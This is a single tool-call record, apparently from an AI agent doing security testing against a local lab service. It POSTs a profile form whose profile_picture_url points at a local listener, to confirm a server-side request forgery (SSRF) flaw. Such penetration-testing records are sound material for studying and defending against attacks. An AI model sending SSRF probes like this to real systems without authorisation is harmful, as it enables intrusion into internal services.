# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"让 SSRF 指向本地监听端口，确认服务器是否真实发起 fetch","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:5555/probe.png"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2NdQ.1Dy-656UjaaWk-ru_rZsK-1VGHk"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_verify_listener"}
```

